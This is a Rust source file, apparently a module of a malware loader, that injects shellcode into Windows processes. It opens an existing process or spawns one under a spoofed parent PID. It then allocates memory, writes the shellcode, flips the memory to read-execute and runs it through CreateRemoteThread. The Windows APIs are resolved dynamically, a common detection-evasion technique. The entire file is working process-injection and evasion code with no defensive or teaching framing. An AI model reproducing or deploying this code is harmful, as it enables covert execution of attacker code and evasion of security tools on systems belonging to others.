// injection.rs
// Shellcode injection dispatcher.
//
// Consumes a TargetResult from target_select:
//
//   Existing(pid)  — opens the running process with inject rights and injects
//                    directly, no process spawning.
//
//   ToSpawn(path)  — spawns the process with a spoofed parent PID, waits for
//                    its DLL chain to settle, then injects.
//
// Both paths share the same VirtualAllocEx → WriteProcessMemory →
// VirtualProtect(RX) → CreateRemoteThread tail — never RWX.

use std::ffi::c_void;
use std::ptr::null_mut;

use windows::Win32::System::Threading::{
    PROCESS_INFORMATION, STARTUPINFOEXW, STARTUPINFOW,
    LPPROC_THREAD_ATTRIBUTE_LIST, EXTENDED_STARTUPINFO_PRESENT,
};

use crate::dynload;
use crate::target_select::{find_inject_target, TargetResult};
use crate::utils::to_wide_null;

const PARENT_PROCESS_ATTR: usize = 0x00020000;
const PROCESS_ALL_ACCESS:  u32   = 0x001FFFFF;
const INJECT_ACCESS:       u32   = 0x0002 | 0x0008 | 0x0020; // CREATE_THREAD | VM_OPERATION | VM_WRITE
const PAGE_READWRITE:      u32   = 0x04;
const PAGE_EXECUTE_READ:   u32   = 0x20;
const MEM_COMMIT_RESERVE:  u32   = 0x3000;

pub fn inject(parent_pid: u32, shellcode: &[u8]) -> Result<(), String> {
    let target = find_inject_target().ok_or("no injectable target found")?;
    match target {
        TargetResult::Existing(pid)    => inject_existing(pid, shellcode),
        TargetResult::ToSpawn(path)    => inject_spawned(parent_pid, &path, shellcode),
    }
}

// ── Shared injection tail ─────────────────────────────────────────────────────

unsafe fn do_inject(proc_handle: *mut c_void, shellcode: &[u8]) -> Result<(), String> {
    let fn_valloc_ex   = dynload::virtual_alloc_ex()    .ok_or("VirtualAllocEx")?;
    let fn_vprotect_ex = dynload::virtual_protect_ex()  .ok_or("VirtualProtectEx")?;
    let fn_write_mem   = dynload::write_process_memory() .ok_or("WriteProcessMemory")?;
    let fn_crt         = dynload::create_remote_thread() .ok_or("CreateRemoteThread")?;
    let fn_close       = dynload::close_handle()         .ok_or("CloseHandle")?;

    let mem = fn_valloc_ex(
        proc_handle, null_mut(),
        shellcode.len(), MEM_COMMIT_RESERVE, PAGE_READWRITE,
    );
    if mem.is_null() {
        return Err("VirtualAllocEx failed".into());
    }

    if fn_write_mem(
        proc_handle, mem,
        shellcode.as_ptr() as *const c_void, shellcode.len(), null_mut(),
    ) == 0 {
        return Err("WriteProcessMemory failed".into());
    }

    let mut old: u32 = 0;
    fn_vprotect_ex(proc_handle, mem, shellcode.len(), PAGE_EXECUTE_READ, &mut old);

    let h_thread = fn_crt(
        proc_handle, null_mut(), 0,
        Some(std::mem::transmute(mem)),
        null_mut(), 0, null_mut(),
    );
    if !h_thread.is_null() {
        let _ = fn_close(h_thread);
    }

    Ok(())
}

// ── Path A: inject into an already-running process ────────────────────────────

fn inject_existing(pid: u32, shellcode: &[u8]) -> Result<(), String> {
    unsafe {
        let fn_open  = dynload::open_process().ok_or("OpenProcess")?;
        let fn_close = dynload::close_handle().ok_or("CloseHandle")?;

        let handle = fn_open(INJECT_ACCESS, 0, pid);
        if handle.is_null() {
            return Err("OpenProcess failed for existing target".into());
        }

        let result = do_inject(handle, shellcode);
        let _ = fn_close(handle);
        result
    }
}

// ── Path B: spawn a new process with PPID spoof then inject ───────────────────

fn inject_spawned(parent_pid: u32, target_path: &str, shellcode: &[u8]) -> Result<(), String> {
    unsafe {
        let fn_open_process   = dynload::open_process()           .ok_or("OpenProcess")?;
        let fn_close_handle   = dynload::close_handle()           .ok_or("CloseHandle")?;
        let fn_init_attr      = dynload::init_proc_thread_attr()  .ok_or("InitializeProcThreadAttributeList")?;
        let fn_update_attr    = dynload::update_proc_thread_attr().ok_or("UpdateProcThreadAttribute")?;
        let fn_delete_attr    = dynload::delete_proc_thread_attr().ok_or("DeleteProcThreadAttributeList")?;
        let fn_create_process = dynload::create_process_w()       .ok_or("CreateProcessW")?;
        let fn_sleep          = dynload::sleep()                  .ok_or("Sleep")?;

        // ── Open spoofed parent ───────────────────────────────────────────────
        let parent_handle = fn_open_process(PROCESS_ALL_ACCESS, 0, parent_pid);
        if parent_handle.is_null() {
            return Err("OpenProcess (parent) failed".into());
        }

        // ── Build PROC_THREAD_ATTRIBUTE_LIST ──────────────────────────────────
        let mut attr_size: usize = 0;
        fn_init_attr(null_mut(), 1, 0, &mut attr_size);

        let mut attr_buf = vec![0u8; attr_size];
        let attr_list    = attr_buf.as_mut_ptr() as *mut c_void;

        if fn_init_attr(attr_list, 1, 0, &mut attr_size) == 0 {
            let _ = fn_close_handle(parent_handle);
            return Err("InitializeProcThreadAttributeList failed".into());
        }

        if fn_update_attr(
            attr_list, 0, PARENT_PROCESS_ATTR,
            &parent_handle as *const *mut c_void as *const c_void,
            std::mem::size_of::<*mut c_void>(),
            null_mut(), null_mut(),
        ) == 0 {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            return Err("UpdateProcThreadAttribute failed".into());
        }

        // ── Spawn target with spoofed parent ──────────────────────────────────
        let mut si_ex: STARTUPINFOEXW = std::mem::zeroed();
        si_ex.StartupInfo.cb  = std::mem::size_of::<STARTUPINFOEXW>() as u32;
        si_ex.lpAttributeList = LPPROC_THREAD_ATTRIBUTE_LIST(attr_list as *mut _);

        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();
        let mut path_wide = to_wide_null(target_path);

        if fn_create_process(
            null_mut(), path_wide.as_mut_ptr(),
            null_mut(), null_mut(), 0,
            EXTENDED_STARTUPINFO_PRESENT.0,
            null_mut(), null_mut(),
            &si_ex as *const STARTUPINFOEXW as *const STARTUPINFOW,
            &mut pi,
        ) == 0 {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            return Err("CreateProcessW failed".into());
        }

        // Allow DLL chain to settle before injecting.
        fn_sleep(500);

        let result = do_inject(pi.hProcess.0 as *mut c_void, shellcode);

        fn_delete_attr(attr_list);
        let _ = fn_close_handle(parent_handle);
        let _ = fn_close_handle(pi.hProcess.0 as *mut c_void);
        let _ = fn_close_handle(pi.hThread.0 as *mut c_void);

        result
    }
}
